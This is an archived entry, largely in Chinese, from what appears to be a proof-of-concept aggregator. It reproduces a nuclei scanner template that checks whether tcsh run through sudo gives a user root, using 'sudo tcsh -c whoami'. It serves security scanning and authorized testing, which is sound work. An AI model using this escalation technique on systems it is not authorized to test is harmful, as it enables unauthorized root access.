---
title: 'privesc-tcsh: tcsh - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: tcsh
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tcsh.yaml
biupoc_url: https://poc.biu.life/ti/6pBBlnOhpvOSaVqsao2VVhLt1cV7D_F5UQdBcoxzhbrmljmXzVhcqG4vZddslK9w6FILe5wDvMStsbbGbw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tcsh.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-tcsh: tcsh - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6pBBlnOhpvOSaVqsao2VVhLt1cV7D_F5UQdBcoxzhbrmljmXzVhcqG4vZddslK9w6FILe5wDvMStsbbGbw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tcsh
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

tcsh is a Unix shell based on and compatible with the C shell (csh). It provides a command-line interface for interacting with the operating system and executing commands.

## PoC

```yaml
id: privesc-tcsh

info:
  name: tcsh - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    tcsh is a Unix shell based on and compatible with the C shell (csh). It provides a command-line interface for interacting with the operating system and executing commands.
  reference:
    - https://gtfobins.github.io/gtfobins/tcsh/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,tcsh,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      tcsh -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo tcsh -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100c490abc59c63fe0334fac11ae02370adb7c5c01c92d61824e8677b366ade4ee802200aff3f00dfd0137733b69839d47b54b3c28e9faa003a23ee75682ad9a77d6337:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-tcsh-tcsh-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-tcsh-tcsh-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tcsh.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
